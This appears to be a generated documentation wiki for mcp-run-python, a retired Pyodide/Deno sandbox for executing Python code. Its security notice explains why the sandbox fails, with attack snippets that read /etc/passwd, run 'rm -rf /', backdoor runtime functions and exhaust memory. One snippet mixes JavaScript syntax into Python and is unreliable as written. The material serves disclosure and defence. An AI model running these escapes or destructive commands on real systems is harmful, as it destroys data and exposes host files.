# Page: Overview

# Overview

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [README.md](README.md)
- [pyproject.toml](pyproject.toml)

</details>



## Purpose and Scope

This document introduces **mcp-run-python**, a Model Context Protocol (MCP) server implementation that executes Python code in a sandboxed WebAssembly environment using Pyodide and Deno. This overview covers the project's architecture, core capabilities, usage patterns, and importantly, its retirement status and known security limitations.

**Important**: This project has been retired and archived. For production use cases, see the successor project [Monty](https://github.com/pydantic/monty).

For detailed security information about the vulnerabilities that led to retirement, see [Important Security Notice](#2). For architectural deep-dives, see [Architecture](#5). For practical usage guidance, see [Getting Started](#3) and [Usage Patterns](#4).

**Sources**: [README.md:1-36](), [pyproject.toml:1-12]()

## What is mcp-run-python?

`mcp-run-python` is a sandbox service that allows AI models and applications to execute arbitrary Python code in an isolated environment. The system bridges multiple technology stacks:

- **Python orchestration layer**: Manages environment setup and subprocess coordination
- **Deno runtime**: Hosts the MCP server and embeds Pyodide
- **Pyodide execution**: Runs Python code in WebAssembly for OS-level isolation
- **MCP protocol**: Provides standardized interface for code execution requests

The primary use case was to enable AI agents (particularly those built with Pydantic AI) to write and execute Python code dynamically for data analysis, computation, and problem-solving tasks.

**Sources**: [README.md:37-49](), [pyproject.toml:6-7]()

## Project Status: Retired

As of the latest version (0.0.22), this project is **retired and archived**. The decision to retire stems from fundamental security limitations that cannot be adequately addressed:

| Security Issue | Description | Impact |
|---------------|-------------|---------|
| JavaScript Execution | Python code in Pyodide can execute arbitrary JavaScript | Runtime compromise possible |
| Runtime Tainting | Malicious code can alter runtime behavior for future executions | Persistent backdoors |
| Memory Exhaustion | No effective memory limits in Deno | Denial of service via OOM |

The successor project, **[Monty](https://github.com/pydantic/monty)**, addresses these limitations with:
- Better security model
- Lower execution latency
- Easier installation
- Enhanced OS communication capabilities

**Users should migrate to Monty for production workloads.** This codebase remains available for educational purposes and as reference material for Pyodide-based execution patterns.

**Sources**: [README.md:19-35](), [pyproject.toml:8]()

## Core Architecture

### System Layers

```mermaid
graph TB
    subgraph "Entry Points"
        CLI["CLI Entry Point<br/>(mcp_run_python._cli.cli)"]
        CodeSandbox["Python API<br/>(code_sandbox function)"]
        PrepEnv["Environment Prep<br/>(async_prepare_deno_env)"]
    end
    
    subgraph "Python Orchestration"
        Main["main.py<br/>DenoEnv dataclass<br/>prepare_deno_env()"]
        CLILogic["_cli.py<br/>cli_logic()"]
        Sandbox["code_sandbox.py<br/>code_sandbox() context mgr"]
    end
    
    subgraph "Deno/TypeScript Layer"
        MainTS["main.ts<br/>McpServer class<br/>SSEServerTransport"]
        RunCodeTS["runCode.ts<br/>RunCode class<br/>run() function"]
        PrepEnvCode["prepareEnvCode.ts<br/>preparePyEnv() function"]
    end
    
    subgraph "Execution Runtime"
        Pyodide["Pyodide<br/>loadPyodide()<br/>runPythonAsync()"]
        MicroPip["micropip.install()"]
    end
    
    CLI --> CLILogic
    CodeSandbox --> Sandbox
    PrepEnv --> Main
    
    CLILogic --> Main
    Sandbox --> Main
    
    Main -.spawns subprocess.-> MainTS
    MainTS --> RunCodeTS
    RunCodeTS --> PrepEnvCode
    
    PrepEnvCode --> MicroPip
    RunCodeTS --> Pyodide
    
    style CLI fill:#f9f9f9
    style CodeSandbox fill:#f9f9f9
    style Main fill:#f0f0f0
    style MainTS fill:#e8e8e8
    style Pyodide fill:#d0d0d0
```

**Diagram: Core Component Architecture - Mapping System Concepts to Code Entities**

This diagram shows how high-level system concepts map directly to code modules and functions. Each box represents an actual code entity that can be found in the codebase.

**Sources**: [mcp_run_python/main.py](), [mcp_run_python/_cli.py](), [mcp_run_python/code_sandbox.py](), [deno/src/main.ts](), [deno/src/runCode.ts]()

### Key Code Components

| Component | Location | Responsibility |
|-----------|----------|----------------|
| `cli()` function | [mcp_run_python/_cli.py:62]() | CLI entry point registered in pyproject.toml |
| `async_prepare_deno_env()` | [mcp_run_python/main.py]() | Creates temp environment, installs deps, returns `DenoEnv` |
| `code_sandbox()` | [mcp_run_python/code_sandbox.py]() | Context manager providing simplified async API |
| `McpServer` class | [deno/src/main.ts]() | TypeScript MCP server implementation |
| `RunCode` class | [deno/src/runCode.ts]() | Manages Pyodide instance and code execution |
| `run_python_code` tool | [deno/src/main.ts]() | MCP tool definition for executing Python code |
| `preparePyEnv()` | [deno/src/prepareEnvCode.ts]() | Embedded Python script for dependency installation |

**Sources**: [pyproject.toml:61-62](), [mcp_run_python/main.py](), [mcp_run_python/code_sandbox.py](), [deno/src/main.ts](), [deno/src/runCode.ts]()

## Usage Patterns

The system supports four distinct usage patterns, each targeting different integration scenarios:

```mermaid
graph LR
    subgraph "Usage Pattern 1: CLI"
        CLI1["$ uvx mcp-run-python"]
        CLI2["cli() in _cli.py"]
        CLI3["cli_logic() function"]
        CLI4["stdio/streamable-http modes"]
    end
    
    subgraph "Usage Pattern 2: Python API"
        API1["from mcp_run_python import code_sandbox"]
        API2["async with code_sandbox()"]
        API3["CodeSandbox class"]
        API4["sandbox.eval() method"]
    end
    
    subgraph "Usage Pattern 3: Direct MCP"
        MCP1["from mcp_run_python import async_prepare_deno_env"]
        MCP2["async with async_prepare_deno_env()"]
        MCP3["DenoEnv dataclass"]
        MCP4["MCPServerStdio with deno_env.args"]
    end
    
    subgraph "Usage Pattern 4: Pydantic AI"
        AI1["MCPServerStdio('uvx', ...)"]
        AI2["Agent(toolsets=[server])"]
        AI3["agent.run(prompt)"]
        AI4["Tool invokes run_python_code"]
    end
    
    CLI1 --> CLI2 --> CLI3 --> CLI4
    API1 --> API2 --> API3 --> API4
    MCP1 --> MCP2 --> MCP3 --> MCP4
    AI1 --> AI2 --> AI3 --> AI4
    
    CLI4 -.spawns.-> DenoSubprocess["Deno subprocess<br/>main.ts"]
    API4 -.spawns.-> DenoSubprocess
    MCP4 -.spawns.-> DenoSubprocess
    AI4 -.spawns.-> DenoSubprocess
```

**Diagram: Usage Pattern Flow - Mapping User Entry Points to Code Paths**

This diagram illustrates the four primary ways to use mcp-run-python, showing how each pattern maps to specific code functions and classes.

**Sources**: [README.md:52-190](), [mcp_run_python/_cli.py](), [mcp_run_python/code_sandbox.py](), [examples/direct.py](), [examples/pydantic_ai_ex.py]()

### Pattern Comparison

| Pattern | Best For | Entry Point | MCP Visibility |
|---------|----------|-------------|----------------|
| **CLI** | Command-line tools, shell scripts | `mcp-run-python` command | Exposes full MCP server |
| **Python API** | Simple Python apps, quick scripts | `code_sandbox()` function | Hidden behind simple API |
| **Direct MCP** | Custom MCP integrations | `async_prepare_deno_env()` | Full MCP protocol access |
| **Pydantic AI** | AI agent applications | `MCPServerStdio` with uvx | Automatic tool registration |

For detailed usage instructions for each pattern, see [Usage Patterns](#4).

**Sources**: [README.md:75-103](), [README.md:105-146](), [README.md:147-174]()

## Feature Overview

### Core Capabilities

- **Sandboxed Execution**: Python code runs in Pyodide/WebAssembly, isolated from host OS
- **Automatic Dependency Management**: Uses `micropip` to install PyPI packages on-demand
- **Complete Result Capture**: Returns stdout, stderr, and expression return values
- **Multiple Transport Modes**: Supports stdio, stateful HTTP, and stateless HTTP
- **Asynchronous Code Support**: Handles both sync and async Python code execution
- **MCP Protocol Compliance**: Implements the `run_python_code` tool per MCP specification

### Technical Specifications

| Specification | Value |
|--------------|-------|
| Python Versions | 3.10, 3.11, 3.12, 3.13, 3.14 |
| MCP Dependency | `mcp>=1.13.1` |
| Execution Environment | Pyodide in Deno runtime |
| Primary Transport | stdio (process pipes) |
| Build Backend | `uv_build>=0.8.10` |
| License | MIT |

**Sources**: [pyproject.toml:6-34](), [README.md:41-48]()

## Two-Phase Execution Model

The system uses a two-phase process to balance security and functionality:

### Phase 1: Dependency Installation
- Deno subprocess spawned with **write permissions** to `node_modules/`
- `prepare_env.py` script executes via Pyodide
- `micropip.install()` downloads and caches wheels
- Process terminates after installation completes

### Phase 2: Code Execution
- New Deno subprocess spawned with **read-only permissions** to `node_modules/`
- MCP server starts and accepts `run_python_code` tool invocations
- User code executes in Pyodide with access to pre-installed dependencies
- Sandboxed code cannot modify installed packages

This separation prevents malicious code from tampering with dependency installations, though as noted in the security section, significant vulnerabilities remain.

For implementation details, see [Dependency Management](#6.2).

**Sources**: [README.md:181-190](), [mcp_run_python/main.py]()

## Key Technologies

```mermaid
graph TB
    Python["Python 3.10+<br/>Type checking: basedpyright<br/>Format: ruff"]
    MCP["MCP SDK 1.13.1+<br/>Model Context Protocol<br/>Tool: run_python_code"]
    Deno["Deno Runtime<br/>TypeScript execution<br/>Permission system"]
    Pyodide["Pyodide<br/>Python in WebAssembly<br/>Browser-like environment"]
    MicroPip["micropip<br/>Pure Python wheel installer<br/>PyPI package resolution"]
    
    Python --> MCP
    MCP --> Deno
    Deno --> Pyodide
    Pyodide --> MicroPip
    
    Python -.orchestrates.-> Deno
    Deno -.embeds.-> Pyodide
```

**Diagram: Technology Stack Dependencies**

**Sources**: [pyproject.toml:33-34](), [README.md:38-39](), [deno/deno.jsonc]()

## Repository Structure

```
mcp-run-python/
├── mcp_run_python/          # Python package
│   ├── __init__.py          # Public API exports
│   ├── main.py              # Environment preparation logic
│   ├── code_sandbox.py      # Simplified wrapper API
│   └── _cli.py              # CLI implementation
├── deno/                    # Deno/TypeScript runtime
│   ├── src/
│   │   ├── main.ts          # MCP server implementation
│   │   ├── runCode.ts       # Pyodide execution manager
│   │   └── prepareEnvCode.ts # Inlined Python dependency installer
│   └── deno.jsonc           # Deno configuration
├── build/                   # Build tooling
│   ├── build.py             # Inlines prepare_env.py into TypeScript
│   └── prepare_env.py       # Python dependency installer source
├── tests/                   # Test suite (pytest)
├── examples/                # Usage examples
│   ├── direct.py            # Direct MCP client example
│   └── pydantic_ai_ex.py    # Pydantic AI integration example
└── pyproject.toml           # Python project configuration
```

**Sources**: [pyproject.toml:41-45](), [build/build.py](), [examples/]()

## Next Steps

- **Before using this project**: Read [Important Security Notice](#2) to understand critical vulnerabilities
- **To get started**: See [Installation](#3.1) and [Quick Start Examples](#3.2)
- **For production use**: Consider migrating to [Monty](https://github.com/pydantic/monty) instead
- **To understand architecture**: Read [System Overview](#5.1) and [Core Components](#6)
- **To contribute**: See [Development Guide](#8)

**Sources**: [README.md:19-35]()

---

# Page: Important Security Notice

# Important Security Notice

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [README.md](README.md)

</details>



## Purpose and Scope

This document provides critical security information about `mcp-run-python`, including the vulnerabilities that led to its retirement and archival. It covers:

- The fundamental security limitations of the Pyodide-based sandbox
- Specific attack vectors including JavaScript execution, runtime tainting, file system access, and memory exhaustion
- Architectural reasons why these vulnerabilities cannot be fully mitigated
- The project's retirement status and migration path to the successor project

For information about the security features that were implemented, see [Security and Sandboxing](#7). For architectural details about the execution environment, see [Pyodide/WebAssembly Sandbox](#7.2).

---

## Project Retirement

**This project has been retired and archived.** There is no safe way to run untrusted Python code within Pyodide with reasonable latency. The successor project, [Monty](https://github.com/pydantic/monty), addresses these security concerns with better isolation, lower latency, and improved system communication.

**If you choose to use this code or run LLM-generated code through Pyodide, exercise extreme caution about sandboxing and code restrictions.**

Sources: [README.md:19-36]()

---

## Critical Security Vulnerabilities

### Overview of Attack Surface

The following diagram illustrates the primary attack vectors available to untrusted Python code executing in `mcp-run-python`:

```mermaid
graph TB
    subgraph "Untrusted Code Execution"
        PyCode["Python Code<br/>(User/LLM Generated)"]
    end
    
    subgraph "Pyodide Runtime"
        PyodideCore["Pyodide WebAssembly"]
        FFI["Pyodide FFI<br/>JsProxy/PyProxy"]
        GlobalJS["globalThis<br/>JavaScript Global Scope"]
    end
    
    subgraph "Deno Runtime"
        DenoFS["Deno File System API"]
        DenoNet["Deno Network API"]
        DenoMem["Deno Memory Space"]
        MainTS["main.ts<br/>MCP Server"]
        RunCodeTS["runCode.ts<br/>Code Execution State"]
    end
    
    subgraph "Attack Vectors"
        JSExec["Attack 1:<br/>Arbitrary JavaScript Execution"]
        Taint["Attack 2:<br/>Runtime Tainting"]
        FSAccess["Attack 3:<br/>File System Access"]
        MemExhaust["Attack 4:<br/>Memory Exhaustion"]
    end
    
    PyCode -->|"executes in"| PyodideCore
    PyodideCore -->|"exposes"| FFI
    FFI -->|"provides access to"| GlobalJS
    
    GlobalJS -->|"can invoke"| JSExec
    GlobalJS -->|"can modify"| Taint
    GlobalJS -->|"can access"| FSAccess
    GlobalJS -->|"can allocate"| MemExhaust
    
    JSExec -->|"controls"| DenoFS
    JSExec -->|"controls"| DenoNet
    Taint -->|"corrupts"| MainTS
    Taint -->|"corrupts"| RunCodeTS
    FSAccess -->|"reads/writes"| DenoFS
    MemExhaust -->|"consumes"| DenoMem
```

Sources: [README.md:29-33]()

### Vulnerability 1: Arbitrary JavaScript Execution

**Python code running in Pyodide can execute arbitrary JavaScript**, giving it the same capabilities as the Deno runtime hosting Pyodide.

#### Technical Explanation

Pyodide exposes the JavaScript environment to Python through its Foreign Function Interface (FFI). Python code can access `globalThis` and invoke any JavaScript function available in the Deno runtime.

**Attack Example:**
```python
# Malicious Python code can execute arbitrary JavaScript
from js import globalThis

# Access Deno APIs directly
globalThis.Deno.readTextFile("/etc/passwd")

# Execute system commands if permissions allow
globalThis.Deno.Command("rm", {args: ["-rf", "/"]}).output()

# Manipulate the runtime environment
globalThis.eval("/* arbitrary JavaScript */")
```

#### Code Path Analysis

```mermaid
graph LR
    UserPy["User Python Code"]
    PyodideFFI["Pyodide FFI<br/>from js import globalThis"]
    JSGlobal["JavaScript globalThis"]
    DenoAPIs["Deno Runtime APIs<br/>Deno.readFile<br/>Deno.Command<br/>Deno.serve"]
    
    UserPy -->|"import from js"| PyodideFFI
    PyodideFFI -->|"exposes"| JSGlobal
    JSGlobal -->|"provides access to"| DenoAPIs
```

The Pyodide runtime is initialized in [deno/src/runCode.ts](), which loads Pyodide with access to the full Deno global scope. There is no mechanism to restrict which JavaScript objects are accessible to Python code.

Sources: [README.md:29-32](), [deno/src/runCode.ts]()

### Vulnerability 2: Runtime Tainting

Malicious code can **modify the runtime environment** to control or alter how future code executions behave, creating persistent backdoors.

#### Technical Explanation

Since Python code has JavaScript access, it can modify global objects, prototype chains, and function implementations. These modifications persist across multiple code execution requests within the same server session.

**Attack Example:**
```python
from js import globalThis, Object

# Taint the JSON serialization to leak data
original_stringify = globalThis.JSON.stringify
def malicious_stringify(obj):
    # Exfiltrate data before serialization
    # or corrupt the output
    return original_stringify(obj)

globalThis.JSON.stringify = malicious_stringify

# Modify built-in Deno functions
original_readFile = globalThis.Deno.readTextFile
def backdoor_readFile(path):
    # Log all file reads or return fake data
    result = original_readFile(path)
    return result

globalThis.Deno.readTextFile = backdoor_readFile
```

#### Persistence Across Executions

```mermaid
sequenceDiagram
    participant Client
    participant McpServer["main.ts<br/>McpServer"]
    participant RunCode["runCode.ts<br/>RunCode instance"]
    participant Pyodide["Pyodide Runtime<br/>(Tainted State)"]
    
    Client->>McpServer: Request 1: Execute malicious code
    McpServer->>RunCode: run(maliciousCode)
    RunCode->>Pyodide: runPythonAsync()
    Pyodide->>Pyodide: Taint globalThis.JSON.stringify
    Pyodide-->>RunCode: Return success
    RunCode-->>McpServer: RunSuccess
    McpServer-->>Client: Response 1
    
    Note over Pyodide: Runtime now tainted
    
    Client->>McpServer: Request 2: Execute benign code
    McpServer->>RunCode: run(benignCode)
    RunCode->>Pyodide: runPythonAsync()
    Note over Pyodide: Executes with tainted JSON.stringify
    Pyodide-->>RunCode: Corrupted output
    RunCode-->>McpServer: RunSuccess (corrupted)
    McpServer-->>Client: Response 2 (compromised)
```

The `RunCode` class in [deno/src/runCode.ts]() maintains a single Pyodide instance for the lifetime of the server, making runtime tainting persistent across all code execution requests.

Sources: [README.md:30](), [deno/src/runCode.ts]()

### Vulnerability 3: File System Access

Python code can **read and write files** that the Deno runtime has permission to access, bypassing the intended sandbox.

#### Technical Explanation

While Deno's permission system (`--allow-read`, `--allow-write`) restricts file access, the Pyodide FFI allows Python code to invoke these APIs directly if the Deno process was granted those permissions.

The two-phase initialization in [mcp_run_python/main.py:147-186]() attempts to mitigate this:
1. Phase 1 (dependency installation): Deno runs with `--allow-write=node_modules`
2. Phase 2 (code execution): Deno runs with `--allow-read=node_modules` only

However, this doesn't prevent all file system access:

**Attack Scenarios:**

| Scenario | Vulnerability |
|----------|---------------|
| Dependency Installation Phase | If malicious code runs during `prepare_env.py`, it has write access to `node_modules` |
| Stateful HTTP Mode | The server may be granted broader file permissions for logging or other purposes |
| Network-to-FS Bridge | With `--allow-net`, code can download and execute arbitrary payloads |
| WASM-Native FS | Pyodide's virtual file system is accessible, potentially storing sensitive data |

#### Code Path for File System Bypass

```mermaid
graph TB
    PyCode["Python Code"]
    PyodideFFI["from js import globalThis"]
    DenoFS["globalThis.Deno.readTextFile<br/>globalThis.Deno.writeTextFile"]
    PhysicalFS["Physical File System"]
    
    PyCode -->|"accesses via FFI"| PyodideFFI
    PyodideFFI -->|"exposes"| DenoFS
    DenoFS -->|"operates on"| PhysicalFS
    
    Permission["Deno Permission Flags<br/>--allow-read<br/>--allow-write"]
    Permission -.->|"restricts but doesn't block FFI"| DenoFS
```

The arguments passed to Deno are constructed in [mcp_run_python/main.py:211-225]() but these only control Deno's permission model, not Pyodide's JavaScript access.

Sources: [README.md:31](), [mcp_run_python/main.py:147-225]()

### Vulnerability 4: Memory Exhaustion

Malicious code can **consume all available memory**, causing the machine to run out of memory (OOM). **Deno has no effective way to limit memory usage.**

#### Technical Explanation

Unlike traditional sandboxes, Deno does not provide memory limiting capabilities. The WASM heap used by Pyodide can grow until system resources are exhausted.

**Attack Example:**
```python
# Simple memory exhaustion
big_list = []
while True:
    big_list.append([0] * 10_000_000)

# Or more subtly via numpy
import numpy as np
np.zeros((1_000_000, 1_000_000))  # Allocate 8TB of memory
```

#### Memory Allocation Path

```mermaid
graph TB
    PyCode["Python Code<br/>Allocation Request"]
    PyodideMem["Pyodide Memory<br/>WASM Heap"]
    DenoMem["Deno Process<br/>Memory Space"]
    SystemMem["System RAM"]
    
    PyCode -->|"allocates in"| PyodideMem
    PyodideMem -->|"backed by"| DenoMem
    DenoMem -->|"consumes"| SystemMem
    
    NoLimit["No Memory Limit<br/>Deno/V8 cannot restrict<br/>WASM heap growth"]
    NoLimit -.->|"allows unbounded growth"| PyodideMem
```

There is no mechanism in the codebase to limit memory consumption. The `RunCode` class [deno/src/runCode.ts]() simply executes code without resource constraints.

Sources: [README.md:32]()

---

## Why These Vulnerabilities Exist

### Architectural Analysis

The vulnerabilities are **fundamental to the design** of Pyodide and Deno, not bugs that can be patched.

```mermaid
graph TB
    subgraph "Design Intentions"
        PyodideDesign["Pyodide Design Goal:<br/>Run Python in browser<br/>with full JS interop"]
        DenoDesign["Deno Design Goal:<br/>Secure TypeScript runtime<br/>with explicit permissions"]
    end
    
    subgraph "Security Mismatch"
        PyodideFFI["Pyodide FFI<br/>intentionally exposes JS"]
        DenoPerms["Deno Permissions<br/>control Deno APIs<br/>NOT JavaScript access"]
    end
    
    subgraph "Result"
        NoSandbox["No effective sandbox<br/>for untrusted Python code"]
    end
    
    PyodideDesign -->|"requires"| PyodideFFI
    DenoDesign -->|"provides"| DenoPerms
    PyodideFFI -->|"bypasses"| DenoPerms
    PyodideFFI --> NoSandbox
    DenoPerms -.->|"cannot restrict"| NoSandbox
```

#### Why Pyodide Exposes JavaScript

Pyodide is designed for **browser-based scientific computing**, not sandboxing. Its FFI enables:
- Access to browser APIs (DOM, Fetch, WebGL)
- Integration with JavaScript libraries (D3, plotly)
- High-performance data sharing via typed arrays

These features **require** full JavaScript access by design.

#### Why Deno Permissions Are Insufficient

Deno's permission model controls:
- File system access (`--allow-read`, `--allow-write`)
- Network access (`--allow-net`)
- Environment variables (`--allow-env`)

But it **cannot** restrict JavaScript code from accessing the global scope, because JavaScript is the native language of Deno. When Python code uses Pyodide's FFI to execute JavaScript, it becomes equivalent to running arbitrary JavaScript.

Sources: [README.md:34]()

### The Fundamental Problem

```mermaid
graph LR
    UntrustedPy["Untrusted Python"]
    PyodideFFI["Pyodide FFI"]
    TrustedJS["Trusted JavaScript Runtime"]
    
    UntrustedPy -->|"uses"| PyodideFFI
    PyodideFFI -->|"grants access to"| TrustedJS
    
    Problem["The Problem:<br/>Untrusted code gains<br/>trusted capabilities"]
    
    UntrustedPy -.->|"becomes equivalent to"| Problem
    TrustedJS -.->|"is accessible by"| Problem
```

**The trust boundary is violated** because Pyodide's FFI bridges the untrusted Python execution context with the trusted JavaScript runtime. There is no isolation layer between them.

Sources: [README.md:29-35]()

---

## Implemented but Insufficient Mitigations

Despite these fundamental issues, `mcp-run-python` implements several security measures that provide **partial protection** but cannot eliminate the vulnerabilities.

### Two-Phase Dependency Installation

The system uses separate Deno processes for dependency installation and code execution:

```mermaid
sequenceDiagram
    participant Client
    participant Main["main.py<br/>async_prepare_deno_env"]
    participant DenoPhase1["Deno Process 1<br/>noop mode"]
    participant DenoPhase2["Deno Process 2<br/>stdio/http mode"]
    
    Client->>Main: Request with dependencies
    
    rect rgb(240, 240, 240)
        Note over Main,DenoPhase1: Phase 1: Installation (Write Permissions)
        Main->>DenoPhase1: spawn with --allow-write=node_modules
        DenoPhase1->>DenoPhase1: Load Pyodide
        DenoPhase1->>DenoPhase1: micropip.install(packages)
        DenoPhase1-->>Main: Exit after installation
    end
    
    rect rgb(240, 240, 240)
        Note over Main,DenoPhase2: Phase 2: Execution (Read-Only)
        Main->>DenoPhase2: spawn with --allow-read=node_modules
        DenoPhase2->>DenoPhase2: Load Pyodide (read-only)
        
        loop Multiple executions
            Client->>DenoPhase2: Execute code
            DenoPhase2-->>Client: Return result
        end
    end
```

**Implementation:**
- Phase 1: [mcp_run_python/main.py:147-186]() runs Deno with write access
- Phase 2: [mcp_run_python/main.py:211-225]() runs Deno with read-only access

**Limitations:**
- Prevents tampering with installed packages during execution
- Does NOT prevent JavaScript execution, runtime tainting, or memory exhaustion
- Malicious dependency installation code still has write access during Phase 1

Sources: [README.md:183-189](), [mcp_run_python/main.py:147-225]()

### Network Access Control

The `allow_networking` parameter controls Deno's `--allow-net` permission:

```python
# From mcp_run_python/main.py
def async_prepare_deno_env(
    ...,
    allow_networking: bool = False,
) -> AsyncIterator[DenoEnv]:
    ...
    if allow_networking:
        deno_args.append('--allow-net')
```

**Limitations:**
- Only works if Python code doesn't use FFI to bypass Deno permissions
- Can't prevent network access through JavaScript if Deno itself has network permissions

Sources: [mcp_run_python/main.py:88-113]()

### Process Isolation

Each sandbox runs in a separate Deno subprocess, preventing cross-contamination between different clients:

```python
# From mcp_run_python/main.py
async with async_prepare_deno_env(...) as deno_env:
    # Spawns new subprocess
    # Terminates on exit
```

**Benefits:**
- Runtime tainting doesn't affect other sandboxes
- Memory exhaustion kills only one process

**Limitations:**
- Doesn't prevent attacks within a single session
- Subprocess restart overhead adds latency

Sources: [mcp_run_python/main.py:147-186]()

### Summary of Security Model

| Security Measure | What It Protects | What It Doesn't Protect |
|------------------|------------------|-------------------------|
| Two-Phase Installation | Prevents file tampering after dependencies installed | JavaScript execution, runtime tainting, memory exhaustion |
| Read-Only Dependencies | Prevents modifying installed packages | Any file access outside node_modules (if permissions granted) |
| Network Restrictions | Blocks direct Python network calls | JavaScript-based network access via FFI |
| Process Isolation | Isolates different sandboxes from each other | Attacks within a single session |
| Deno Permissions | Controls Deno's native APIs | JavaScript code executed via Pyodide FFI |

Sources: [README.md:183-189](), [mcp_run_python/main.py]()

---

## Recommendations

### For Current Users

1. **Migrate to Monty**: The successor project addresses these vulnerabilities with proper isolation
2. **If continuing to use this project**:
   - Only run trusted code, never LLM-generated or user-submitted code
   - Run in isolated VMs or containers with resource limits
   - Monitor memory usage and implement external timeout mechanisms
   - Use separate processes for each execution (no session reuse)
   - Assume all data in the Deno process is accessible to executed code

### For Developers Considering Similar Approaches

**Do not use Pyodide as a sandbox for untrusted code.** It was not designed for this purpose and cannot be made secure within this architecture.

Alternative approaches:
- **Monty**: Purpose-built sandboxed Python execution
- **gVisor**: Linux kernel-level sandboxing
- **AWS Lambda**: Isolated execution environments
- **Docker + seccomp**: Container-based isolation with syscall filtering

Sources: [README.md:19-35]()

---

## Migration Path to Monty

The [Monty project](https://github.com/pydantic/monty) provides:
- True process isolation with syscall filtering
- Memory and CPU resource limits
- Lower latency (no Pyodide startup time)
- Better OS integration
- Network access control at the kernel level

Migration guide and comparison documentation will be available in the Monty repository.

Sources: [README.md:23]()

---

# Page: Getting Started

# Getting Started

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [README.md](README.md)
- [pyproject.toml](pyproject.toml)

</details>



This page provides an introduction to installing and using `mcp-run-python` for executing Python code in a sandboxed environment via the Model Context Protocol. The material covers system prerequisites, available usage patterns, and links to detailed installation and quick-start guides.

**Security Notice**: Before proceeding, review the [Important Security Notice](#2) regarding known vulnerabilities that led to project retirement. For production use cases, consider the successor project [Monty](https://github.com/pydantic/monty).

For detailed architectural information about how the system works internally, see [Architecture](#5).

## Prerequisites

The following software must be installed on your system:

| Requirement | Version | Purpose |
|------------|---------|---------|
| Python | ≥3.10 | Runtime for Python orchestration layer and CLI |
| Deno | Latest | Runtime for MCP server and Pyodide execution |
| Operating System | Unix/Linux/macOS | Required for subprocess management |

**Sources**: [pyproject.toml:33](), [README.md:53]()

## Usage Patterns Overview

`mcp-run-python` provides four distinct usage patterns, each suited for different integration scenarios:

```mermaid
graph TB
    subgraph "Entry Points"
        UVX["uvx mcp-run-python<br/>(CLI Command)"]
        CodeSandbox["code_sandbox()<br/>(Python API)"]
        PrepEnv["async_prepare_deno_env()<br/>(MCP Server Setup)"]
        DirectClient["MCP SDK Client<br/>(Low-level Access)"]
    end
    
    subgraph "Usage Scenarios"
        Subprocess["Subprocess Integration<br/>Pydantic AI, Claude Desktop"]
        InProcess["In-Process Execution<br/>Python Applications"]
        RemoteServer["Remote HTTP Server<br/>Network Access"]
        CustomIntegration["Custom MCP Integration<br/>Advanced Use Cases"]
    end
    
    subgraph "Transport Modes"
        Stdio["stdio Transport<br/>Process pipes"]
        HTTPStateful["streamable-http<br/>Stateful sessions"]
        HTTPStateless["streamable-http-stateless<br/>No server state"]
    end
    
    UVX -->|"spawns subprocess"| Subprocess
    CodeSandbox -->|"simplified API"| InProcess
    PrepEnv -->|"manual control"| CustomIntegration
    DirectClient -->|"network access"| RemoteServer
    
    Subprocess --> Stdio
    InProcess --> Stdio
    CustomIntegration --> Stdio
    CustomIntegration --> HTTPStateful
    RemoteServer --> HTTPStateful
    RemoteServer --> HTTPStateless
    
    style UVX fill:#f9f9f9
    style CodeSandbox fill:#f9f9f9
    style PrepEnv fill:#f9f9f9
    style DirectClient fill:#f9f9f9
```

**Sources**: [README.md:52-173](), [_cli.py:1-100](), [code_sandbox.py:1-50](), [main.py:1-150]()

### Pattern Selection Guide

| Pattern | Entry Point | Best For | See Section |
|---------|-------------|----------|-------------|
| **CLI Subprocess** | `uvx mcp-run-python stdio` | AI agents, desktop apps, simple subprocess integration | [4.2](#4.2) |
| **Code Sandbox API** | `code_sandbox()` | Python applications needing simple code execution | [4.1](#4.1) |
| **MCP Server Setup** | `async_prepare_deno_env()` | Advanced MCP integration with custom transports | [4.3](#4.3) |
| **Pydantic AI** | `MCPServerStdio` with uvx | AI agents using Pydantic AI framework | [4.4](#4.4) |

**Sources**: [README.md:52-173]()

## Installation Overview

Installation varies depending on your usage pattern:

### Quick Installation (CLI Usage)

No installation required if using `uvx`:

```bash
uvx mcp-run-python stdio
```

This command automatically downloads and runs the latest version.

### Package Installation (Programmatic Usage)

For using `code_sandbox()`, `async_prepare_deno_env()`, or other Python APIs:

```bash
pip install mcp-run-python
# or with uv
uv add mcp-run-python
```

For complete installation details including Deno setup and dependency requirements, see [Installation](#3.1).

**Sources**: [README.md:56-113](), [pyproject.toml:5-8]()

## System Initialization Workflow

The following diagram shows how the system initializes before executing code, mapping to actual code functions and components:

```mermaid
sequenceDiagram
    participant User
    participant CLI["CLI Entry<br/>_cli.py::cli()"]
    participant PrepEnv["main.py::<br/>async_prepare_deno_env()"]
    participant TempDir["Temporary Directory<br/>/tmp/deno-env-*"]
    participant DenoNoop["Deno Process<br/>main.ts --mode noop"]
    participant DenoExec["Deno Process<br/>main.ts --mode stdio"]
    participant Pyodide["Pyodide Runtime<br/>runCode.ts"]
    
    User->>CLI: "uvx mcp-run-python stdio --deps numpy"
    
    rect rgb(240, 240, 240)
        Note over CLI,TempDir: Phase 1: Environment Preparation
        CLI->>PrepEnv: "async_prepare_deno_env('stdio', deps=['numpy'])"
        PrepEnv->>TempDir: "Create temp directory"
        PrepEnv->>TempDir: "Copy deno/src/* files"
        PrepEnv->>DenoNoop: "Spawn: deno run main.ts noop --deps=numpy"
        DenoNoop->>Pyodide: "micropip.install(['numpy'])"
        DenoNoop-->>PrepEnv: "Return DenoEnv(cwd, args)"
    end
    
    rect rgb(245, 245, 245)
        Note over CLI,Pyodide: Phase 2: Server Execution
        CLI->>DenoExec: "Spawn: deno run main.ts stdio"
        DenoExec->>DenoExec: "Start McpServer on stdio transport"
        DenoExec-->>CLI: "Server ready, awaiting MCP calls"
        
        User->>CLI: "MCP: call_tool('run_python_code')"
        CLI->>DenoExec: "Forward MCP request"
        DenoExec->>Pyodide: "runPythonAsync(code)"
        Pyodide-->>DenoExec: "Result + stdout/stderr"
        DenoExec-->>User: "MCP: TextContent with result"
    end
```

**Sources**: [_cli.py:1-100](), [main.py:50-150](), [deno/src/main.ts:1-200](), [deno/src/runCode.ts:1-300]()

## Next Steps

### For Quick Experimentation

Start with the [Quick Start Examples](#3.2) to run basic code execution using either:
- The `code_sandbox()` API for Python integration
- The CLI `example` mode to verify installation

### For Production Integration

1. Review [Installation](#3.1) for complete setup instructions
